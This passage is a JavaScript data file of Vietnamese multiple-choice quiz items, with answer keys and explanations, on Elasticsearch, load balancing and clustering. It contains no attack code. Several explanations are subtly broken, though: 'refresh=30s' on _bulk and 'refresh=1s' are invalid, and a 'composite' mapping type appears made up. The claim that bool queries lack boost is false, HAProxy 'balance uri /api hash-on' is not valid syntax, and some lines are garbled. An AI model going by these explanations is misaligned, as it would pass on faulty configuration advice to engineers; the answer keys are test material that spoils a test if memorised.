      explain: '**Mô hình:** Elasticsearch là **near real-time (NRT)**. Ghi vào in-memory buffer + translog; `refresh` (mặc định 1s) tạo segment mới và mở cho search.\n\n```json\nPUT /products/_settings\n{ "index": { "refresh_interval": "30s" } }\n```\n\nTrade-off:\n\n| | Index throughput | Search latency (visibility) |\n|---|---|---|\n| `1s` (mặc định) | Cao | Thấp |\n| `30s`-`5m` | Rất cao | Chậm |\n\n**Khi cần đọc ngay sau ghi:**\n\n```bash\ncurl -X POST "localhost:9200/products/_doc?refresh=wait_for" -d @doc.json\n# hoac tuong doi\ncurl -X POST "localhost:9200/products/_update_by_query?refresh=wait_for" ...\n```\n\nHoặc dùng `refresh=1s` tạm rồi đổi lại. `refresh=true` là **tốn kém** (mỗi request tạo segment) -> không dùng trong production bulk.\n\n**Tối ưu bulk ingest:**\n\n```bash\nPOST /_bulk?refresh=30s\n```\n\nvà **giảm shard** cho index log-heavy (30-50GB/shard).',
      refs: ['https://www.elastic.co/guide/en/elasticsearch/reference/current/near-real-time.html']
    },
    {
      id: 'es-10', topic: 'elasticsearch', level: 'advanced',
      question: 'Sự khác biệt giữa `query` và `filter` trong DSL của Elasticsearch?',
      options: [
        '`query` có tính điểm (score) và dùng cho full-text search; `filter` không tính điểm, cacheable -> nhanh hơn, dùng cho điều kiện chính xác (term, range, bool must_not)',
        'Không khác biệt',
        '`filter` mới được dùng trong ES 8',
        '`query` chỉ dùng cho aggregation'
      ],
      answer: 0,
      explain: '```json\nGET /products/_search\n{\n  "query": {\n    "bool": {\n      "must":   [ { "match": { "name": "mechanical keyboard" } } ],  // co score\n      "filter": [\n        { "term": { "brand": "Keychron" } },                          // khong score\n        { "range": { "price": { "gte": 50, "lte": 200 } } }            // khong score\n      ],\n      "must_not": [ { "term": { "in_stock": false } } ]\n    }\n  }\n}\n```\n\n- `must` + `should`: **context** (điểm liên quan) — tính `_score`\n- `filter` + `must_not`: **context không tính điểm** — chạy ở "non-scoring" mode, dùng **cached filter cache** -> rất nhanh\n- `must_not` **không bao giờ** tính điểm\n\n**Best practice:** đưa mọi điều kiện không liên quan vào `filter`. `bool` filter được cache sau lần query đầu -> giảm I/O.\n\nNgoài ra: `bool` query không có `boost`, `filter` chỉ dùng được trong `bool`, `constant_score` để ép score cố định.',
      refs: ['https://www.elastic.co/guide/en/elasticsearch/reference/current/query-dsl-bool-query.html']
    },
    {
      id: 'es-11', topic: 'elasticsearch', level: 'advanced',
      question: 'Sự khác biệt giữa `match` và `term` query?',
      options: [
        '`term` dùng giá trị **chưa phân tích**, khớp chính xác trong inverted index (keyword/number); `match` phân tích input theo analyzer của field rồi tìm (text)',
        '`match` nhanh hơn `term`',
        '`term` dùng cho full-text, `match` cho exact',
        'Không khác biệt'
      ],
      answer: 0,
      explain: '```json\n// Tu dong: phan tich "Brown Fox" thanh ["brown","fox"] -> match neu\n{ "match": { "name": "Brown Fox" } }\n\n// Khong phan tich: phai khop dung gia tri trong index\n{ "term": { "brand": "Keychron" } }\n{ "term": { "price": 89.99 } }\n{ "term": { "tags": "mechanical" } }   // tags la keyword\n```\n\n**Sai lầm phổ biến:** dùng `term` trên field `text` -> không kết quả (vì index lưu token, không lưu "brown fox" nguyên văn). Nhớ: `term` cho field `text` phải dùng `.keyword` sub-field.\n\nTương tự:\n\n- `match_phrase` — các từ xuất hiện đúng thứ tự (đã phân tích)\n- `terms` — nhiều giá trị, tương đương `IN` của SQL\n- `range` — so sánh số/ngày\n- `exists` — field có tồn tại và khác null\n\n```json\n{ "query": { "match": { "name": { "query": "keyboard", "operator": "and" } } } }\n```',
      refs: ['https://www.elastic.co/guide/en/elasticsearch/reference/current/query-dsl-term-query.html']
    },
    {
      id: 'es-12', topic: 'elasticsearch', level: 'expert',
      question: 'Vì sao **mapping explosion** (sau này gọi là field explosion) là vấn đề nghiêm trọng?',
      options: [
        'Mỗi field mới tạo thêm cấu trúc trong mỗi segment -> heap tăng, cluster chậm dần; xảy ra khi field name động (user-defined attributes, timestamp ms...) -> phải dùng flattened type hoặc giới hạn',
        'Làm tăng tốc độ query',
        'Làm index nhỏ hơn',
        'Không ảnh hưởng gì'
      ],
      answer: 0,
      explain: '**Nguyên nhân:** field name động, ví dụ log với `labels.user_123`, `labels.session_456`, mỗi request tạo field mới.\n\n**Hậu quả:**\n\n- Mỗi field tốn heap (`fielddata`, `doc values`)\n- `mapping` phình to -> `_cluster/state` chậm, cluster "brownout"\n- Segment explosion -> nhiều file, merge tốn CPU\n\n**Giải pháp:**\n\n```json\n// 1. flattened - tat ca sub-key vao mot field\nPUT /logs\n{\n  "mappings": {\n    "properties": {\n      "labels": { "type": "flattened" },\n      "event":   { "type": "keyword" }\n    }\n  }\n}\n\n// 2. Object array - nhan hon\n{ "tags": [\"a\", \"b\"] }\n\n// 3. Composite (doc_values) - ES 8.11+\n{ "my_join_field\": { "type": \"composite\" } }\n```\n\n**Phát hiện sớm:**\n\n```bash\nGET /_field_usage_stats   # ES 8.15+\ - bao cao field it su dung\nGET /_mapping\nGET /_cat/indices?v&h=index,docs.count,store.size,fielddata.size\n```\n\nGiới hạn: `index.mapping.total_fields.limit` (mặc định 1000) -> vượt sẽ **reject** document.',
      refs: ['https://www.elastic.co/guide/en/elasticsearch/reference/current/mapping.html#mapping-limit']
    },
    {
      id: 'es-13', topic: 'elasticsearch', level: 'expert',
      question: 'Vì sao **không nên** dùng Elasticsearch làm nguồn dữ liệu chính (source of truth)?',
      options: [
        'ES là search/analytics engine, không phải hệ quản trị giao dịch: không có transaction ACID, không có foreign key, độ trễ ghi (refresh) không tức thì, index không thể xoá/đổi số shard; nên dùng RDBMS/NoSQL làm system of record và ES làm read model/search index',
        'Vì ES không mở rộng được',
        'Vì ES tốn nhiều RAM',
        'Vì ES không hỗ trợ JSON'
      ],
      answer: 0,
      explain: '**Giới hạn cốt lõi của ES:**\n\n| Tính năng | ES | RDBMS |\n|---|---|---|\n| Transaction ACID | Không | Có |\n| Foreign key / join | Không | Có |\n| Update một phần document | Xoá + index lại (chậm) | UPDATE |\n| Sửa mapping/số shard | Không (phải reindex) | Linh hoạt |\n| Độ trễ ghi | ~1s (NRT) | Immediate |\n| Durability | Translog + flush | WAL |\n\n**Kiến trúc chuẩn (CQRS):**\n\n```\n[App] --> write --> [PostgreSQL]  (system of record)\n                    |\n                    | CDC (Debezium / Kafka Connect)\n                    v\n              [Kafka] --> [Consumer] --> [Elasticsearch]  (search index)\n                                          |\n                                          v\n                                    [Search API] --> [App]\n```\n\nCông cụ đồng bộ: **Debezium** (CDC từ MySQL/Postgres), **Logstash**, **Kafka Connect**, hoặc **Elastic Agent/Elasticsearch Ingest Pipeline**.\n\nNếu cần đọc gần real-time mà độ trễ 1s không chấp nhận được, dùng **change streams** (MongoDB, PostgreSQL logical replication) để đẩy sang ES gần như tức thì.',
      refs: ['https://www.elastic.co/guide/en/elasticsearch/reference/current/']
    },

    /* ======================= LOAD BALANCER ======================= */
    {
      id: 'lb-01', topic: 'loadbalancer', level: 'basic',
      question: 'Load balancer hoạt động như thế nào trong kiến trúc web?',
      options: [
        'Nhận request từ client, chọn backend server phù hợp theo thuật toán cân bằng, chuyển tiếp request và trả response; đồng thời health check và gỡ server lỗi khỏi pool',
        'Tăng băng thông server',
        'Lưu cache toàn bộ website',
        'Mã hoá traffic'
      ],
      answer: 0,
      explain: '**Chức năng chính của LB:**\n\n1. **Phân phối tải**: round-robin, least-connections, IP hash, weighted\n2. **Health check**: định kỳ kiểm tra backend, gỡ khỏi pool nếu fail (failover)\n3. **Kết nối tới backend**: cân bằng ở **tầng L4 (TCP)** hoặc **L7 (HTTP)**\n4. **Sticky session**: ghim user ở một backend (dựa trên cookie/IP hash)\n5. **SSL termination**: nhận HTTPS ở LB, giảm tải CPU cho backend\n6. **Rate limiting / WAF**: bảo vệ backend\n7. **Observability**: log, metric, tracing\n\n**L4 vs L7:**\n\n| | L4 (TCP) | L7 (HTTP) |\n|---|---|---|\n| Hiểu nội dung | Không | Có (URL, header, cookie) |\n| Routing | theo IP:port | theo path, host, header |\n| Overhead | Rất thấp | Cao hơn |\n| Sticky session | IP hash | Cookie |\n| Ví dụ | HAProxy TCP mode, AWS NLB | Nginx, HAProxy HTTP mode, AWS ALB |\n\nMột kiến trúc phổ biến: Client → LB (Nginx/HAProxy) → App Servers → Cache/DB, kèm LB cho DB (PgBouncer, ProxySQL).',
      refs: ['https://www.haproxy.com/documentation/haproxy-configuration-guide/']
    },
    {
      id: 'lb-02', topic: 'loadbalancer', level: 'basic',
      question: 'Các thuật toán **round-robin**, **least-connections**, **IP hash** khác nhau thế nào?',
      options: [
        'Round-robin: luân phiên; Least-connections: chọn server ít kết nối nhất (hợp với request thời gian xử lý khác nhau); IP hash: cùng IP client luôn tới cùng server (sticky)',
        'Round-robin nhanh nhất, hash chậm nhất',
        'Không có khác biệt về hành vi',
        'Least-connections chỉ dùng cho database'
      ],
      answer: 0,
      explain: '```nginx\n# HAProxy - cac che do pho bien\nbalance roundrobin\nbalance leastconn\nbalance source        # IP hash\nbalance hdr(User-Agent) hash-on\nbalance uri /api hash-on\n\n# Nginx\nupstream backend {\n    least_conn;\n    server 10.0.0.11:8080 max_fails=3 fail_timeout=30s;\n    server 10.0.0.12:8080;\n    keepalive 32;\n}\n```\n\n**Chọn thuật toán:**\n\n- **Round-robin**: server đồng đều, request đều về thời gian -> đơn giản, hiệu quả\n- **Least-connections**: server có request chậm/tồn đọng -> tránh nghẽn\n- **IP hash**: cần sticky session (không stateless) -> lưu ý NAT/CDN làm nhiều user cùng IP\n- **Weighted**: server mạnh hơn nhận nhiều traffic hơn\n\n**Weighted round-robin** là lựa chọn cân bằng cho cụm server không đồng đều.',
      refs: ['https://nginx.org/en/docs/http/ngx_http_upstream_module.html']
    },
    {
      id: 'lb-03', topic: 'loadbalancer', level: 'advanced',
      question: '**Health check** của load balancer nên được cấu hình thế nào?',
      options: [
        'Kiểm tra endpoint chuyên dụng `/health` hoặc `/health/ready` trả 2xx, có `interval`, `timeout`, `retries/fails` và `rise`; endpoint phải kiểm tra cả dependency thật (DB) chứ không chỉ process còn sống',
        'Chỉ kiểm tra TCP port có mở',
        'Kiểm tra mỗi 60 giây, không cần timeout',
        'Dựa vào log ứng dụng'
      ],
      answer: 0,
      explain: '```nginx\nupstream backend {\n    server 10.0.0.11:8080 max_fails=3 fail_timeout=30s;\n    server 10.0.0.12:8080 max_fails=3 fail_timeout=30s;\n    keepalive 32;\n}\n\nlocation = /health {\n    access_log off;\n    proxy_pass http://backend;\n}\n```\n\n```haproxy\nbackend app\n  balance leastconn\n  option httpchk GET /health/ready\n  http-check expect status 200\n  default-server check inter 5s rise 2 fall 3 timeout 2s\n  server s1 10.0.0.11:8080 check\n  server s2 10.0.0.12:8080 check\n```\n\n**Health check nên làm gì:**\n\n1. Kiểm tra app **vẫn sống** (không crash)\n2. Kiểm tra dependency **sẵn sàng** (DB, cache kết nối được)\n3. Trả **503** khi chưa sẵn sàng (đang warm-up)\n\n```java\n// Spring Boot Actuator\nmanagement.endpoint.health.probes.enabled=true\nmanagement.health.livenessstate.enabled=true\nmanagement.health.readinessstate.enabled=true\n```\n\n**Liveness vs Readiness:**\n\n- **Liveness** -> container còn sống? fail -> restart\n- **Readiness** -> sẵn sàng nhận traffic? fail -> gỡ khỏi LB\n\nKhông nên dùng cùng một endpoint cho cả hai.',
      refs: ['https://www.haproxy.com/documentation/haproxy-configuration-guide/proxying-websites/']
    },
    {
      id: 'lb-04', topic: 'loadbalancer', level: 'advanced',
      question: '**Sticky session** (session affinity) có ưu và nhược điểm gì?',
      options: [
        'Ưu: giữ state phiến (session trong RAM) đúng backend, không cần shared store. Nhược: mất cân bằng tải, giảm HA (mất backend = mất user), vấn đề khi deploy/restart, và lộ địa chỉ nội bộ',
        'Chỉ có ưu điểm',
        'Chỉ có nhược điểm',
        'Làm tăng throughput'
      ],
      answer: 0,
      explain: '**Ưu điểm:** đơn giản, không cần thay đổi app (nếu app lưu session trong RAM), đôi khi tăng hit rate cache.\n\n**Nhược điểm:**\n\n- **Mất cân bằng**: user bị ghim ở server chậm\n- **Giảm HA**: chết 1/3 server -> mất 1/3 dung lượng session\n- **Ràng buộc triển khai**: deploy phiên bản mới -> phải đợi session hết hạn hoặc drain traffic\n- **Lộ địa chỉ nội bộ**: client nhận response có địa chỉ backend (cần proxy trả kết quả)\n- **Vấn đề failover**: request sau khi chuyển server -> mất session\n\n**Giải pháp tốt hơn:**\n\n- Ứng dụng **stateless** + token (JWT) hoặc session store tập trung (Redis)\n- Hoặc **consistent hashing** / rendezvous hashing để giảm số lần remap khi thêm/bớt server\n\n```nginx\nupstream backend {\n    hash $cookie_SESSIONID consistent;\n    server 10.0.0.11:8080;\n    server 10.0.0.12:8080;\n    server 10.0.0.13:8080;\n}\n```\n\n`consistent` giảm remap so với plain hash khi có thay đổi membership.',
      refs: ['https://nginx.org/en/docs/http/ngx_http_upstream_module.html#ip_hash']
    },
    {
      id: 'lb-05', topic: 'loadbalancer', level: 'advanced',
      question: 'Khi đặt LB ở **tầng L7** với reverse proxy, cần cấu hình header nào để backend nhận đúng thông tin?',
      options: [
        '`X-Forwarded-For` (IP client thật), `X-Forwarded-Proto` (scheme), `X-Forwarded-Host` (host gốc), và `X-Real-IP`; backend phải **chỉ tin** header từ LB đã xác thực',
        'Chỉ cần `X-Forwarded-For`',
        'Không cần header nào',
        'Chỉ cần `Host` header'
      ],
      answer: 0,
      explain: '```nginx\nlocation / {\n    proxy_pass http://backend;\n    proxy_set_header Host              $host;\n    proxy_set_header X-Real-IP         $remote_addr;\n    proxy_set_header X-Forwarded-For   $proxy_add_x_forwarded_for;\n    proxy_set_header X-Forwarded-Proto $scheme;\n    proxy_set_header X-Forwarded-Host  $host;\n    proxy_set_header X-Forwarded-Port  $server_port;\n}\n```\n\n```nginx\n# Bao ve: khong tin header tu client gui len\nproxy_set_header X-Forwarded-For $remote_addr;\n```\n\n**Vấn đề bảo mật:** nếu backend tin mù quáng `X-Forwarded-For` mà không có proxy nào ghi đè, attacker tự set header -> giả mạo IP -> bypass rate limit theo IP, log sai, audit sai.\n\n**Giải pháp:**\n\n- Luôn **ghi đè** (set) thay vì append khi LB là điểm tin cậy đầu tiên\n- Hoặc dùng `realip` module với `set_real_ip_from` chỉ định dải IP của LB:\n\n```nginx\nset_real_ip_from 10.0.0.0/8;\nreal_ip_header X-Forwarded-For;\n```\n\n- Backend dùng `RemoteIpValve` (Tomcat) hoặc `server.forward-headers-strategy` (Spring Boot).',
      refs: ['https://nginx.org/en/docs/http/ngx_http_proxy_module.html']
    },
    {
      id: 'lb-06', topic: 'loadbalancer', level: 'advanced',
      question: '**Nginx `proxy_pass`** khác `upstream` block như thế nào?',
      options: [
        '`proxy_pass` chỉ định đích của request; `upstream` định nghĩa *nhóm* server + thuật toán LB (round-robin, least_conn, keepalive). Kết hợp cả hai mới có cân bằng',
        'Không khác biệt',
        '`upstream` là cách viết cũ của `proxy_pass`',
        '`proxy_pass` chỉ dùng cho HTTPS'
      ],
      answer: 0,
      explain: '```nginx\nupstream backend_pool {\n    least_conn;\n    server 10.0.0.11:8080 max_fails=3 fail_timeout=30s;\n    server 10.0.0.12:8080;\n    server 10.0.0.13:8080;\n    keepalive 64;\n}\n\nserver {\n    listen 80;\n    location /api/ {\n        proxy_pass http://backend_pool;      # KHONG co duong dan -> giu nguyen URI\n        proxy_http_version 1.1;\n        proxy_set_header Connection \"\";\n        proxy_set_header X-Forwarded-For $proxy_add_x_forwarded_for;\n        proxy_set_header X-Forwarded-Proto $scheme;\n    }\n}\n```\n\n**Khác biệt quan trọng về URI:**\n\n```nginx\nlocation /api/ { proxy_pass http://backend_pool; }        # /api/users -> /api/users\nlocation /api/ { proxy_pass http://backend_pool/; }       # /api/users -> /users\nlocation /api/ { proxy_pass http://backend:8080/other/; } # /api/users -> /other/users\n```\n\nCó dấu `/` cuối -> Nginx thay thế tiền tố `location` bằng phần path trong `proxy_pass`. Không có -> giữ nguyên URI gốc.\n\n**keepalive** với upstream: cần `proxy_http_version 1.1` + `proxy_set_header Connection \"\"` để tái sử dụng connection tới backend (giảm overhead TCP/TLS handshake).',
      refs: ['https://nginx.org/en/docs/http/ngx_http_upstream_module.html']
    },
    {
      id: 'lb-07', topic: 'loadbalancer', level: 'expert',
      question: 'Vì sao **timeout** của LB cần cấu hình cẩn thận?',
      options: [
        'Timeout quá ngắn -> cắt request hợp lệ (502/504) dù backend chỉ chậm; quá dài -> giữ connection mở, tích luỹ connection, tăng rủi ro exhaustion và làm chậm failover',
        'Timeout chỉ ảnh hưởng đến hiển thị log',
        'Timeout càng lớn càng tốt',
        'Timeout không liên quan đến HA'
      ],
      answer: 0,
      explain: '```nginx\nlocation / {\n    proxy_pass http://backend;\n    proxy_connect_timeout 5s;    # TCP handshake toi backend\n    proxy_send_timeout    60s;   # gui request toi backend\n    proxy_read_timeout    60s;   # nhan response tu backend\n    proxy_next_upstream error timeout http_502 http_503 http_504;\n    proxy_next_upstream_tries 2;\n    keepalive_timeout 75s;\n    client_max_body_size 20m;\n    client_body_timeout 30s;\n}\n```\n\n**Nguyên tắc:**\n\n| Timeout | Giá trị gợi ý | Ghi chú |\n|---|---|---|\n| `proxy_connect_timeout` | 2–5s | TCP handshake thường rất nhanh |\n| `proxy_read_timeout` | 30–60s | Không nên để 300s |\n| `proxy_send_timeout` | 30–60s | |\n| `keepalive_timeout` | 30–75s | Khớp `keepalive_timeout` của client |\n| `client_body_timeout` | 30s | Chống slowloris |\n\n**Quan trọng:** timeout của LB và của backend phải **nhất quán**. Nếu LB timeout 60s nhưng backend 120s, client nhận 504 trong khi backend vẫn xử lý -> tải lặp lại khi retry -> **retry storm**.\n\nBật `proxy_next_upstream` để failover sang backend khác khi lỗi, nhưng chỉ dùng cho **idempotent** request (GET/HEAD), tránh retry không an toàn với POST.',
      refs: ['https://nginx.org/en/docs/http/ngx_http_proxy_module.html']
    },
    {
      id: 'lb-08', topic: 'loadbalancer', level: 'expert',
      question: 'Cân bằng tải cho **database** khác gì vì sao web server?',
      options: [
        'DB có connection giới hạn và stateful -> cần connection pooler (PgBouncer, ProxySQL, MaxScale) để tái sử dụng connection và giới hạn số kết nối thật, thường dùng transaction pooling thay vì session pooling',
        'Giống hệt, chỉ khác port',
        'DB không cần load balancer',
        'Chỉ dùng cho NoSQL'
      ],
      answer: 0,
      explain: '**Vấn đề:** mỗi app instance giữ N connection -> `N × số instance` có thể vượt `max_connections` của PostgreSQL, và connection đắm giới thiếu (TCP + auth + memory).\n\n**PgBouncer — 3 chế độ pooling:**\n\n| Chế độ | Cách hoạt động | Dùng khi |\n|---|---|---|\n| `session` | Giữ connection suốt session | Cần `SET`/`LISTEN`/`prepare statement` |\n| `transaction` | Trả connection về pool sau mỗi transaction | **Mặc định, phổ biến nhất** |\n| `statement` | Trả sau mỗi statement | Autocommit, workload đơn giản |\n\n```ini\n[databases]\napp = host=10.0.0.10 port=5432 dbname=orders\n\n[pgbouncer]\nlisten_addr = 0.0.0.0\nlisten_port = 6432\npool_mode = transaction\nmax_client_conn = 1000\ndefault_pool_size = 20\nreserve_pool_size = 5\nserver_reset_query = DISCARD ALL\n```\n\n**Lưu ý:** transaction pooling **không hỗ trợ** `PREPARE`/`SET` trong session và `pg_advisory_lock` session-level -> cần đổi sang `pgbouncer` (pgx) hoặc transaction-scoped lock.\n\nNgoài ra còn **read replica** + read/write splitting (PgBouncer, ProxySQL) và **sharding** khi scale ngang.',
      refs: ['https://www.pgbouncer.org/config.html']
    },
    {
      id: 'lb-09', topic: 'loadbalancer', level: 'expert',
      question: 'So sánh **HAProxy**, **Nginx** và **Envoy** khi làm load balancer?',
      options: [
        'HAProxy: chuyên L4/L7, cấu hình mạnh về health check và failover; Nginx: web server + proxy phổ biến, dễ vận hành; Envoy: proxy hiệu năng cao (C++), chuẩn x86 trong service mesh, có xDS config động',
        'Cả ba hoàn toàn giống nhau',
        'Nginx không làm được load balancing',
        'Envoy chỉ dùng cho HTTP'
      ],
      answer: 0,
      explain: '| | HAProxy | Nginx | Envoy |\n|---|---|---|---|\n| Ngôn ngữ | C | C | C++ |\n| Tầng | L4 + L7 | L4 + L7 | L4 + L7 |\n| Điểm mạnh | Health check, ACL, LB mạnh | Dễ dùng, static file, rewrite | Hiệu năng, xDS, mesh |\n| Config động | Reload / Runtime API | Reload | **xDS API** (control plane) |\n| Service mesh | Ít | Không | **Tiêu chuẩn** (Istio, Consul) |\n| Độ phổ biến | Cao trong infra | Rất cao | Cao trong cloud-native |\n\n**Envoy** có tính năng đặc biệt: `xDS` (config từ control plane), **outlier detection**, retry budget, circuit breaker, **WASM filter**, và telemetry chi tiết.\n\n**HAProxy** nổi tiếng với `check`, `backup server`, `httpchk`, và khả năng **agent-based health check**.\n\nChọn: web app phổ biến -> Nginx; hạ tầng/TCP/DB -> HAProxy; service mesh, cloud-native, cần config động -> Envoy.',
      refs: ['https://www.envoyproxy.io/docs/envoy/latest/']
    },
    {
      id: 'lb-10', topic: 'loadbalancer', level: 'advanced',
      question: '**Circuit breaker** trong kiến trúc có tác dụng gì?',
      options: [
        'Ngắt gọi đến service đang lỗi/quá tải sau N lỗi liên tiếp, trả lỗi nhanh thay vì chờ timeout -> ngăn **cascading failure** lan rộng hệ thống',
        'Tăng số connection tối đa',
        'Cache lại response',
        'Mã hoá traffic'
      ],
      answer: 0,
      explain: '**Bài toán cascading failure:** service A chậm -> LB đợi timeout -> connection bị giữ -> hết connection pool -> service B cũng chậm -> toàn hệ thống sập.\n\n**Circuit breaker 3 trạng thái:**\n\n```\nCLOSED  --(lỗi > ngưỡng)-->  OPEN\n  ^                            |\n  |                            | (sau cooldown, thử 1 request)\n  +--(thành công)-------------+-->  HALF_OPEN\n                                   |\n                             (thành công)--> CLOSED\n                             (thất bại)--> OPEN\n```\n\n**Cấu hình (resilience4j):**\n\n```yaml\nresilience4j.circuitbreaker.instances.orderService:\n  slidingWindowType: COUNT_BASED\n  slidingWindowSize: 20\n  failureRateThreshold: 50\n  minimumNumberOfCalls: 10\n  waitDurationInOpenState: 30s\n  permittedNumberOfCallsInHalfOpenState: 3\n```\n\n**Đi kèm:**\n\n- **Timeout** (chặn chờ vô hạn)\n- **Retry** có backoff + **giới hạn số lần**\n- **Bulkhead** (giới hạn số thread/connection cho mỗi dependency)\n- **Load shedding** (từ chối request khi hệ thống quá tải)\n- **Hedging request** (gửi request tới 2 backend, lấy kết quả nhanh nhất — chỉ cho read idempotent)\n\nLưu ý: retry không phải lúc nào cũng tốt — retry sai có thể làm tải tăng khi hệ thống đang chết.',
      refs: ['https://resilience4j.readme.io/docs/circuitbreaker']
    },
    {
      id: 'lb-11', topic: 'loadbalancer', level: 'advanced',
      question: 'Khi deploy ứng dụng mới, làm sao tránh downtime (zero-downtime deployment)?',
      options: [
        'Rolling update: dựng instance mới song song, chờ health check pass rồi mới thêm vào pool LB và dần rút traffic từ instance cũ (drain), cuối cùng mới terminate',
        'Stop toàn bộ server cũ rồi start server mới',
        'Deploy trực tiếp lên production lúc nửa đêm',
        'Chỉ cần restart nhanh'
      ],
      answer: 0,
      explain: '**Quy trình rolling/blue-green:**\n\n```bash\n# 1. Kiem tra app truoc khi deploy\ncurl -s https://staging/health | jq .\n\n# 2. Deploy ban canary (1 instance, 5% traffic)\n# 3. Theo doi metric: error rate, latency p95, saturation\nkubectl rollout status deploy/myapp\nkubectl rollout undo deploy/myapp      # rollback nhanh\n\n# 4. Tang dan traffic theo tung buoc\n```\n\n**Yêu cầu quan trọng:**\n\n1. **Health check readiness** phải đúng -> instance mới chỉ vào pool khi thật sự sẵn sàng\n2. **Session stickiness** hoặc **session store dùng chung** để không mất session khi drain\n3. **Backward compatibility**: schema DB phải tương thích cả 2 phiên bản (expand-contract migration)\n4. **Drain**: `nginx -s reload` (graceful), `kubectl delete` với `terminationGracePeriodSeconds` để đủ thời gian xử lý request đang chạy\n\n```yaml\npreStop:\n  exec:\n    command: [\"sh\", \"-c\", \"sleep 15\"]\nterminationGracePeriodSeconds: 30\n```\n\n`preStop` sleep giúp đảm bảo endpoint bị gỡ khỏi LB **trước** khi container chết.',
      refs: ['https://kubernetes.io/docs/concepts/workloads/controllers/deployment/']
    },
    {
      id: 'lb-13', topic: 'loadbalancer', level: 'advanced',
      question: '**Rate limiting** ở tầng LB bảo vệ được những gì?',
      options: [
        'Chống lạm dụng và DDoS ở tầng edge: giới hạn request theo IP/token, bảo vệ backend khỏi bị quá tải, và giảm chi phí bằng cách chặn sớm',
        'Chỉ bảo vệ database',
        'Thay thế WAF',
        'Chỉ dùng cho traffic nội bộ'
      ],
      answer: 0,
      explain: '```nginx\n# Rate limit theo IP: 10 req/s, burst 20\nlimit_req_zone $binary_remote_addr zone=api_limit:10m rate=10r/s;\n\nserver {\n  location /api/ {\n    limit_req zone=api_limit burst=20 nodelay;\n    limit_req_status 429;\n    proxy_pass http://backend;\n  }\n}\n```\n\n```lua\n-- Nginx: rate limit theo API key (OpenResty)\nlimit_req_zone $http_api_key zone=key_limit:10m rate=100r/m;\n```\n\n**Các lớp bảo vệ (từ ngoài vào):**\n\n1. **CDN / DDoS protection** (Cloudflare, CloudFront, AWS Shield)\n2. **WAF** (OWASP rules, geo/IP block)\n3. **Rate limiting** (IP, user, API key, tenant)\n4. **Connection limit** (`limit_conn_zone`)\n5. **Request body size limit** (`client_max_body_size`)\n6. **Timeout** (chống slowloris)\n7. **Circuit breaker** ở tầng app\n\n**Lưu ý:** IP-based rate limiting dễ bị vượt qua bằng proxy/NAT. Với API B2B -> rate limit theo **API key hoặc tenant** sẽ chính xác hơn.',
      refs: ['https://nginx.org/en/docs/http/ngx_http_limit_req_module.html']
    },
    {
      id: 'lb-14', topic: 'loadbalancer', level: 'advanced',
      question: 'Khi nào nên dùng **Global Server Load Balancing (GSLB)**?',
      options: [
        'Khi phục vụ người dùng đa vùng địa lý và cần định tuyến đến vùng gần nhất theo latency, tăng khả năng chịu lỗi vùng và giảm độ trễ',
        'Khi có nhiều server trong cùng một vùng',
        'Khi cần load balancing cho database',
        'Khi dùng Kubernetes'
      ],
      answer: 0,
    explain: '**GSLB** (DNS-based) phân phối traffic giữa **nhiều vùng/cloud provider**.\n\n**Chiến lược phổ biến:**\n\n- **Latency-based**: chọn vùng có round-trip time thấp nhất (dùng Anycast hoặc probe)\n- **Geolocation**: theo vị trí người dùng\n- **Weighted**: chia tỉ lệ traffic theo capacity\n- **Failover**: vùng chính, khi hỏng chuyển sang vùng dự phòng\n- **Multi-cluster**: dùng **Global Traffic Manager** (Cloudflare, Route 53, GCP Cloud DNS routing policy)\n\n**Vấn đề cần cân nhắc:**\n\n- **DNS failover chậm** (do TTL và cache) -> cần **health check chủ động** từ DNS provider\n- **Data locality**: dữ liệu ở vùng A không thể phục vụ vùng B dễ dàng -> cần replication hoặc eventual consistency\n- **Compliance**: dữ liệu phải ở đúng vùng (data residency)\n\n```bash\n# Gaminf\nnslookup app.example.com 8.8.8.8\ndig +short app.example.com\n```\n\nKiểm tra GSLB hiệu quả bằng cách gọi từ nhiều vùng và so sánh `curl -w \'%{time_total}\\n\'`.',
      refs: ['https://developers.cloudflare.com/load-balancing/']
    },

    /* ======================= CLUSTER / HA ======================= */
    {
      id: 'cluster-01', topic: 'cluster', level: 'basic',
      question: 'Một **cluster** trong hệ thống phân tán là gì?',
      options: [
        'Nhóm các máy chủ hoạt động cùng nhau, chia sẻ tải và dữ liệu, đóng vai trò như một hệ thống đơn nhằm tăng khả dụng và hiệu năng',
        'Một nhóm máy chủ dùng chung mật khẩu',
        'Một folder chứa nhiều file',
        'Một bản sao lưu dữ liệu'
      ],
      answer: 0,
      explain: '**Cluster** = tập hợp node phối hợp để cung cấp dịch vụ như một thể thống nhất.\n\nHai mục tiêu chính (lý do để cluster):\n\n1. **High Availability (HA)**: một node chết, dịch vụ không gián đoạn -> cần **failover** và **redundancy**\n2. **Scalability (mở rộng)**: thêm node để tăng throughput -> **scale out**\n\nKèm theo:\n\n- **Load balancing** phân phối request\n- **Data replication** đồng bộ dữ liệu (sync/async)\n- **Quorum/consensus** để các node thống nhất trạng thái (Raft, Paxos)\n- **Monitoring & health check**\n\n**Quan trọng:** cluster **không đồng nghĩa** với HA. Một cluster 3 node với replication factor 1 và cùng một rack có thể mất toàn bộ dữ liệu khi rack hỏng. Cần **failure domain awareness**.\n\nCluster **không đồng nghĩa** với **scalability** tốt: một cluster có thể HA nhưng không scale out tốt, và ngược lại.',
      refs: ['https://en.wikipedia.org/wiki/Computer_cluster']
    },
    {
      id: 'cluster-02', topic: 'cluster', level: 'basic',
      question: '**High Availability** khác **Fault Tolerance** như thế nào?',
      options: [
        'HA = dịch vụ *tiếp tục hoạt động* khi có lỗi (thường kèm thời gian gián đoạn ngắn); Fault Tolerance = *không có* gián đoạn nào, thường đòi hỏi đồng bộ tuyệt đối, chi phí cao',
        'HA áp dụng cho phần cứng, FT cho phần mềm',
        'HA dùng cloud, FT dùng on-premise',
        'Không khác biệt'
      ],
      answer: 0,
